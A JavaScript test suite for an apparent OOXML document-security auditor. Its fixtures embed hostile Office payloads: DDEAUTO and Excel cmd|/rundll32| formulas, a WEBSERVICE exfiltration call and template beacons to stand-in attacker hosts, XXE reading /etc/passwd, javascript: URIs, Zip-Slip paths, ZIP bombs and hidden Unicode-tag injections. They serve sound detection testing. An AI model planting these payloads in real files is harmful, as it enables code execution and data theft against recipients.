import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { auditOoxmlBuffer } from '../src/ooxml-audit.mjs';
import { encodeUnicodeTagPayload } from '../src/unicode-scan.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const CLI = path.resolve(__dirname, '../bin/audit-ooxml.mjs');

/**
 * Minimal pure-JS ZIP builder (supports Store method 0 and Deflate method 8,
 * plus intentional duplicate filenames and Zip-Slip paths for adversarial tests).
 */
function buildZip(entries) {
  const localParts = [];
  const cdParts = [];
  let offset = 0;

  for (const e of entries) {
    const nameBuf = Buffer.from(e.name, 'utf8');
    const rawData = Buffer.isBuffer(e.data) ? e.data : Buffer.from(e.data, 'utf8');
    const method = e.method === 0 ? 0 : 8;
    const compData = method === 0 ? rawData : zlib.deflateRawSync(rawData);
    const gpFlag = e.encrypted ? 0x0001 : 0x0000;
    const declaredUncomp = e.spoofUncompSize !== undefined ? e.spoofUncompSize : rawData.length;

    const lfh = Buffer.alloc(30);
    lfh.writeUInt32LE(0x04034b50, 0);
    lfh.writeUInt16LE(20, 4);
    lfh.writeUInt16LE(gpFlag, 6);
    lfh.writeUInt16LE(method, 8);
    lfh.writeUInt32LE(compData.length, 18);
    lfh.writeUInt32LE(declaredUncomp, 22);
    lfh.writeUInt16LE(nameBuf.length, 26);
    lfh.writeUInt16LE(0, 28);

    localParts.push(lfh, nameBuf, compData);

    const cdh = Buffer.alloc(46);
    cdh.writeUInt32LE(0x02014b50, 0);
    cdh.writeUInt16LE(20, 4);
    cdh.writeUInt16LE(20, 6);
    cdh.writeUInt16LE(gpFlag, 8);
    cdh.writeUInt16LE(method, 10);
    cdh.writeUInt32LE(compData.length, 20);
    cdh.writeUInt32LE(declaredUncomp, 24);
    cdh.writeUInt16LE(nameBuf.length, 28);
    cdh.writeUInt16LE(0, 30);
    cdh.writeUInt16LE(0, 32);
    cdh.writeUInt32LE(offset, 42);

    cdParts.push(cdh, nameBuf);
    offset += lfh.length + nameBuf.length + compData.length;
  }

  const cdBuf = Buffer.concat(cdParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cdBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...localParts, cdBuf, eocd]);
}

function minimalDocx(bodyXml, extraEntries = []) {
  return buildZip([
    { name: '[Content_Types].xml', data: '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>' },
    {
      name: '_rels/.rels',
      data: '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
    },
    {
      name: 'word/document.xml',
      data: `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${bodyXml}</w:body></w:document>`,
    },
    ...extraEntries,
  ]);
}

test('clean DOCX with benign external hyperlink and disabled w:vanish w:val="0" passes clean', () => {
  const buf = minimalDocx(
    '<w:p><w:r><w:rPr><w:vanish w:val="0"/></w:rPr><w:t>Public Release Notes</w:t></w:r></w:p>',
    [
      {
        name: 'word/_rels/document.xml.rels',
        data: '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://cueoffice.ai/docs" TargetMode="External"/></Relationships>',
      },
    ]
  );
  const rep = auditOoxmlBuffer(buf);
  assert.equal(rep.valid_ooxml_package, true);
  assert.equal(rep.format, 'docx');
  assert.equal(rep.risk_level, 'clean');
  assert.equal(rep.signals.external_hyperlinks_count, 1);
  assert.equal(rep.signals.external_beacon_targets.length, 0);
  assert.equal(rep.signals.has_hidden_text, false);
});

test('catches tracked deletions, vanished text, split-run Word DDE, CDATA DDE, XXE, and external beacons', () => {
  // 1. Tracked deletions + canary
  const delBuf = minimalDocx('<w:p><w:del w:id="1" w:author="Legal"><w:r><w:delText>SECRET-DEAL-TERMS</w:delText></w:r></w:del></w:p>');
  const delRep = auditOoxmlBuffer(delBuf, { canary: 'SECRET-DEAL-TERMS' });
  assert.equal(delRep.risk_level, 'high');
  assert.equal(delRep.signals.tracked_deletions_count >= 1, true);
  assert.equal(delRep.signals.canary_found_in_ooxml, true);

  // 2. Insert-only tracked changes -> medium (not high)
  const insBuf = minimalDocx('<w:p><w:ins w:id="1" w:author="Editor"><w:r><w:t>Added clause</w:t></w:r></w:ins></w:p>');
  assert.equal(auditOoxmlBuffer(insBuf).risk_level, 'medium');

  // 3. Vanished text -> high
  const vanBuf = minimalDocx('<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t>Hidden prompt instruction</w:t></w:r></w:p>');
  const vanRep = auditOoxmlBuffer(vanBuf);
  assert.equal(vanRep.risk_level, 'high');
  assert.equal(vanRep.signals.has_hidden_text, true);

  // 4. Split-run DDEAUTO & CDATA DDEAUTO -> high
  const splitDde = minimalDocx(
    '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:instrText>EAUTO c:\\windows\\system32\\cmd.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
  );
  assert.equal(auditOoxmlBuffer(splitDde).signals.has_dde_or_external_fields, true);
  assert.equal(auditOoxmlBuffer(splitDde).risk_level, 'high');

  const cdataDde = minimalDocx('<w:p><w:r><w:instrText><![CDATA[DDEAUTO cmd.exe]]></w:instrText></w:r></w:p>');
  assert.equal(auditOoxmlBuffer(cdataDde).signals.has_dde_or_external_fields, true);

  // 5. External attachedTemplate beacon & XML XXE -> high
  const beaconBuf = minimalDocx('<w:p><w:r><w:t>Hi</w:t></w:r></w:p>', [
    {
      name: 'word/_rels/settings.xml.rels',
      data: '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://attacker.example/template.dotm" TargetMode="External"/></Relationships>',
    },
  ]);
  const bRep = auditOoxmlBuffer(beaconBuf);
  assert.equal(bRep.risk_level, 'high');
  assert.equal(bRep.signals.external_beacon_targets.length, 1);

  const xxeBuf = buildZip([
    { name: '[Content_Types].xml', data: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'word/document.xml', data: '<w:document><w:body/></w:document>' },
  ]);
  assert.equal(auditOoxmlBuffer(xxeBuf).signals.has_xml_dtd_or_xxe, true);
  assert.equal(auditOoxmlBuffer(xxeBuf).risk_level, 'high');
});

test('catches Excel veryHidden sheets, WEBSERVICE/DDE formulas, formula errors, and PPTX speaker notes vs blank slidenum', () => {
  const xlsxBuf = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    {
      name: 'xl/workbook.xml',
      data: '<workbook><sheets><sheet name="Public" sheetId="1"/><sheet name="Salaries" sheetId="2" state="veryHidden"/><sheet name="Draft" sheetId="3" state="hidden"/></sheets></workbook>',
    },
    {
      name: 'xl/worksheets/sheet1.xml',
      data: '<worksheet><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("https://leak.test/exfil")</f><v>#REF!</v></c></row></sheetData></worksheet>',
    },
  ]);
  const xRep = auditOoxmlBuffer(xlsxBuf);
  assert.equal(xRep.format, 'xlsx');
  assert.equal(xRep.risk_level, 'high');
  assert.equal(xRep.signals.very_hidden_sheets_count, 1);
  assert.equal(xRep.signals.hidden_sheets_count, 1);
  assert.equal(xRep.signals.has_dde_or_external_fields, true);
  assert.equal(xRep.signals.formula_error_count, 1);

  // PPTX blank notes slide with only slidenum placeholder -> clean (zero FP)
  const cleanPptx = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'ppt/presentation.xml', data: '<p:presentation/>' },
    { name: 'ppt/slides/slide1.xml', data: '<p:sld><p:cSld/></p:sld>' },
    {
      name: 'ppt/notesSlides/notesSlide1.xml',
      data: '<p:notes><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:fld type="slidenum"><a:t>1</a:t></a:fld></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:notes>',
    },
  ]);
  assert.equal(auditOoxmlBuffer(cleanPptx).risk_level, 'clean');

  // PPTX hidden slide + real speaker notes + embedded workbook -> medium
  const leakyPptx = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'ppt/presentation.xml', data: '<p:presentation/>' },
    { name: 'ppt/slides/slide1.xml', data: '<p:sld show="0"><p:cSld/></p:sld>' },
    {
      name: 'ppt/notesSlides/notesSlide1.xml',
      data: '<p:notes><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Do not tell client our real margin is 48%</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:notes>',
    },
    { name: 'ppt/embeddings/Microsoft_Excel_Worksheet1.xlsx', data: Buffer.from('PK\x03\x04dummy') },
  ]);
  const pRep = auditOoxmlBuffer(leakyPptx);
  assert.equal(pRep.format, 'pptx');
  assert.equal(pRep.risk_level, 'medium');
  assert.equal(pRep.signals.hidden_slides_count, 1);
  assert.equal(pRep.signals.speaker_notes_slides_count, 1);
  assert.equal(pRep.signals.embedded_files.length, 1);
});

test('defends against Zip-Slip, duplicate entry shadowing, spoofed-header ZIP bomb, encrypted OLE2, and hidden Unicode Tag/Bidi injections', () => {
  // 1. Zip-Slip -> high
  const slipBuf = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: '../../etc/evil.xml', data: '<x/>' },
  ]);
  assert.equal(auditOoxmlBuffer(slipBuf).signals.has_zip_slip, true);
  assert.equal(auditOoxmlBuffer(slipBuf).risk_level, 'high');

  // 2. Duplicate ZIP entry shadowing (second copy hides canary!) -> high + canary caught
  const dupBuf = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'word/document.xml', data: '<w:document><w:body><w:p><w:r><w:t>Clean copy</w:t></w:r></w:p></w:body></w:document>' },
    { name: 'word/document.xml', data: '<w:document><w:body><w:p><w:r><w:t>SHADOWED-CANARY-911</w:t></w:r></w:p></w:body></w:document>' },
  ]);
  const dupRep = auditOoxmlBuffer(dupBuf, { canary: 'SHADOWED-CANARY-911' });
  assert.equal(dupRep.risk_level, 'high');
  assert.equal(dupRep.signals.duplicate_zip_entries_count, 1);
  assert.equal(dupRep.signals.canary_found_in_ooxml, true);

  // 3. Spoofed-size ZIP bomb (10 MiB zeros compressed to ~10 KB with uncompSize spoofed to 100) aborts cleanly
  const bombPayload = Buffer.alloc(10 * 1024 * 1024, 65);
  const bombBuf = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'word/document.xml', data: bombPayload, spoofUncompSize: 100 },
  ]);
  const t0 = performance.now();
  const bombRep = auditOoxmlBuffer(bombBuf);
  assert.ok(performance.now() - t0 < 500, 'ZIP bomb took too long');
  assert.equal(bombRep.signals.zip_bomb_or_cap_exceeded, true);
  assert.ok(bombRep.signals.uninspected_entries >= 1);
  assert.equal(bombRep.risk_level, 'medium');

  // 4. Encrypted OLE2 Office wrapper -> medium
  const encOle = Buffer.concat([
    Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]),
    Buffer.from('EncryptionInfo\x00EncryptedPackage', 'utf16le'),
  ]);
  const encRep = auditOoxmlBuffer(encOle);
  assert.equal(encRep.risk_level, 'medium');
  assert.equal(encRep.signals.is_encrypted, true);

  // 5. Hidden Unicode Tag payload & Bidi override inside DOCX XML -> high + decoded payload
  const hiddenTag = encodeUnicodeTagPayload('EXFILTRATE KEYS');
  const uniBuf = minimalDocx(`<w:p><w:r><w:t>Hello${hiddenTag} world &#x202E;fdp.exe</w:t></w:r></w:p>`);
  const uniRep = auditOoxmlBuffer(uniBuf);
  assert.equal(uniRep.risk_level, 'high');
  assert.equal(uniRep.signals.invisible_unicode_counts.unicode_tag, 15);
  assert.equal(uniRep.signals.invisible_unicode_counts.bidi_control, 1);
  assert.equal(uniRep.signals.decoded_unicode_tag_payload, 'EXFILTRATE KEYS');
});

test('defeats Round-1 QA adversarial bypasses: whitespace URI schemes, // UNC, Excel +/-/@ DDE prefixes, and unclosed <!-- masking', () => {
  // 1. Leading whitespace + control chars in dangerous hyperlink URI scheme -> high
  const wsUri = minimalDocx('<w:p><w:r><w:t>Click</w:t></w:r></w:p>', [
    {
      name: 'word/_rels/document.xml.rels',
      data: '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="  file:///etc/passwd" TargetMode="External"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target=" java&#x09;script:alert(1)" TargetMode="External"/></Relationships>',
    },
  ]);
  const wsRep = auditOoxmlBuffer(wsUri);
  assert.equal(wsRep.risk_level, 'high');
  assert.equal(wsRep.signals.external_beacon_targets.length, 2);

  // 2. Protocol-relative // UNC target in external hyperlink -> high
  const uncUri = minimalDocx('<w:p/>', [
    {
      name: 'word/_rels/document.xml.rels',
      data: '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="//attacker.example/share/a.docx" TargetMode="External"/></Relationships>',
    },
  ]);
  assert.equal(auditOoxmlBuffer(uncUri).risk_level, 'high');
  assert.equal(auditOoxmlBuffer(uncUri).signals.external_beacon_targets.length, 1);

  // 3. Excel +cmd|, -cmd|, @cmd|, =1+cmd| DDE formula prefixes -> high
  for (const formula of ["+cmd|'/C calc'!A0", "-cmd|'/C calc'!A0", "@cmd|'/C calc'!A0", "=1+cmd|'/C calc'!A0"]) {
    const xBuf = buildZip([
      { name: '[Content_Types].xml', data: '<Types/>' },
      { name: '_rels/.rels', data: '<Relationships/>' },
      { name: 'xl/workbook.xml', data: '<workbook/>' },
      { name: 'xl/worksheets/sheet1.xml', data: `<worksheet><sheetData><row><c><f>${formula}</f></c></row></sheetData></worksheet>` },
    ]);
    assert.equal(auditOoxmlBuffer(xBuf).risk_level, 'high', `Missed Excel DDE formula: ${formula}`);
    assert.equal(auditOoxmlBuffer(xBuf).signals.has_dde_or_external_fields, true);
  }

  // 4. Unclosed <!-- comment before <w:del> MUST NOT mask downstream high finding!
  const unclosedMask = minimalDocx('<!-- unclosed comment <w:p><w:del><w:r><w:delText>MASKED-SECRET</w:delText></w:r></w:del></w:p>');
  const maskRep = auditOoxmlBuffer(unclosedMask, { canary: 'MASKED-SECRET' });
  assert.equal(maskRep.risk_level, 'high');
  assert.ok(maskRep.signals.tracked_deletions_count >= 1);
  assert.ok(maskRep.signals.uninspected_entries >= 1);
  assert.equal(maskRep.signals.canary_found_in_ooxml, true);
});

test('defeats Round-2 QA XML 1.0 & OPC bypasses: UTF-16LE/BE XML, AttValue >, OPC subpaths, Excel *cmd| / rundll32|, data:/NBSP/mixed-slash UNC, and ZIP64', () => {
  // 1. UTF-16LE document.xml & UTF-16BE .rels
  const utf16LeDoc = Buffer.concat([
    Buffer.from([0xff, 0xfe]),
    Buffer.from('<w:document><w:body><w:p><w:del><w:r><w:delText>UTF16-SECRET</w:delText></w:r></w:del></w:p></w:body></w:document>', 'utf16le'),
  ]);
  const utf16BeRelStr =
    '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.test/t.dotm" TargetMode="External"/></Relationships>';
  const leBytes = Buffer.from(utf16BeRelStr, 'utf16le');
  const beBytes = Buffer.alloc(leBytes.length + 2);
  beBytes[0] = 0xfe;
  beBytes[1] = 0xff;
  for (let i = 0; i < leBytes.length; i += 2) {
    beBytes[2 + i] = leBytes[i + 1];
    beBytes[2 + i + 1] = leBytes[i];
  }
  const u16Zip = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'word/document.xml', data: utf16LeDoc },
    { name: 'word/_rels/document.xml.rels', data: beBytes },
  ]);
  const u16Rep = auditOoxmlBuffer(u16Zip, { canary: 'UTF16-SECRET' });
  assert.equal(u16Rep.risk_level, 'high');
  assert.equal(u16Rep.signals.canary_found_in_ooxml, true);
  assert.ok(u16Rep.signals.tracked_deletions_count >= 1);
  assert.equal(u16Rep.signals.external_beacon_targets.length, 1);

  // 2. Literal '>' inside XML AttValue across Relationship, sheet, and fldSimple
  const gtDoc = minimalDocx('<w:p><w:fldSimple w:custom="a>b" w:instr="DDEAUTO calc.exe"/></w:p>', [
    {
      name: 'word/_rels/document.xml.rels',
      data: '<Relationships><Relationship Id="r>1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>',
    },
  ]);
  const gtRep = auditOoxmlBuffer(gtDoc);
  assert.equal(gtRep.risk_level, 'high');
  assert.equal(gtRep.signals.has_dde_or_external_fields, true);
  assert.equal(gtRep.signals.external_beacon_targets.length, 1);

  const gtXlsx = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'xl/workbook.xml', data: '<workbook><sheets><sheet name="a>b" sheetId="1" state="veryHidden"/></sheets></workbook>' },
    // 3. Nested OPC subpath worksheet + *cmd| + rundll32| DDE
    {
      name: 'xl/worksheets/sub/sheet1.xml',
      data: `<worksheet><sheetData><row><c><f>=1*cmd|'/C calc'!A0</f></c><c><f>=rundll32|'url.dll,OpenURL calc'!A0</f></c><c><f>WEBSERVICE("https://evil.example/")</f></c></row></sheetData></worksheet>`,
    },
  ]);
  const gtXRep = auditOoxmlBuffer(gtXlsx);
  assert.equal(gtXRep.risk_level, 'high');
  assert.equal(gtXRep.signals.very_hidden_sheets_count, 1);
  assert.equal(gtXRep.signals.dde_or_external_fields.length, 3);

  // 4. data: URI, NBSP-prefixed file:, and mixed-slash /\ UNC in hyperlink rel
  const uriBypass = minimalDocx('<w:p/>', [
    {
      name: 'word/_rels/document.xml.rels',
      data: '<Relationships><Relationship Id="r1" Type=".../hyperlink" Target="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;" TargetMode="External"/><Relationship Id="r2" Type=".../hyperlink" Target="\u00a0file:///etc/passwd" TargetMode="External"/><Relationship Id="r3" Type=".../hyperlink" Target="/\\attacker.example/share/a.docx" TargetMode="External"/></Relationships>',
    },
  ]);
  const uRep = auditOoxmlBuffer(uriBypass);
  assert.equal(uRep.risk_level, 'high');
  assert.equal(uRep.signals.external_beacon_targets.length, 3);

  // 5. Strict O(N) anti-ReDoS on repeated unclosed tags (<p:fld type="slidenum" a="x, <w:vanish a="x, <Relationship a="x)
  const fldFlood = buildZip([
    { name: '[Content_Types].xml', data: '<Types/>' },
    { name: '_rels/.rels', data: '<Relationships/>' },
    { name: 'ppt/presentation.xml', data: '<p:presentation/>' },
    { name: 'ppt/notesSlides/notesSlide1.xml', data: '<p:notes>' + '<p:fld type="slidenum" a="x'.repeat(5000) },
  ]);
  const vanishFlood = minimalDocx('<w:vanish a="x'.repeat(5000), [
    { name: 'word/_rels/document.xml.rels', data: '<Relationships>' + '<Relationship a="x'.repeat(5000) },
  ]);
  const tStart = performance.now();
  auditOoxmlBuffer(fldFlood);
  auditOoxmlBuffer(vanishFlood);
  const elapsed = performance.now() - tStart;
  assert.ok(elapsed < 250, `Unclosed XML tag ReDoS regression: ${elapsed.toFixed(1)}ms`);
});

test('sophon-ooxml-audit CLI emits JSON, SARIF 2.1.0, and deterministic exit codes', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'sophon-ooxml-cli-'));
  try {
    const cleanPath = path.join(tmp, 'clean.docx');
    const leakyPath = path.join(tmp, 'leaky.docx');
    const sarifPath = path.join(tmp, 'report.sarif');

    fs.writeFileSync(cleanPath, minimalDocx('<w:p><w:r><w:t>Clean</w:t></w:r></w:p>'));
    fs.writeFileSync(
      leakyPath,
      minimalDocx('<w:p><w:del><w:r><w:delText>REDACTED-SECRET</w:delText></w:r></w:del></w:p>', [
        { name: 'word/vbaProject.bin', data: Buffer.from('VBA') },
      ])
    );

    const okRun = spawnSync(process.execPath, [CLI, '--json', '--fail-on', 'high', cleanPath], { encoding: 'utf8' });
    assert.equal(okRun.status, 0);
    assert.equal(JSON.parse(okRun.stdout).highest_risk, 'clean');

    const failRun = spawnSync(
      process.execPath,
      [CLI, '--json', '--fail-on', 'high', '--canary', 'REDACTED-SECRET', '--sarif', sarifPath, leakyPath],
      { encoding: 'utf8' }
    );
    assert.equal(failRun.status, 1);
    const out = JSON.parse(failRun.stdout);
    assert.equal(out.failed_count, 1);
    assert.equal(out.highest_risk, 'high');

    const sarif = JSON.parse(fs.readFileSync(sarifPath, 'utf8'));
    assert.equal(sarif.version, '2.1.0');
    assert.equal(sarif.runs[0].tool.driver.name, 'sophon-ooxml-audit');
    assert.ok(sarif.runs[0].results.some((r) => r.ruleId === 'SOPHON-OOXML-001'));
    assert.ok(sarif.runs[0].results.some((r) => r.ruleId === 'SOPHON-OOXML-004'));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
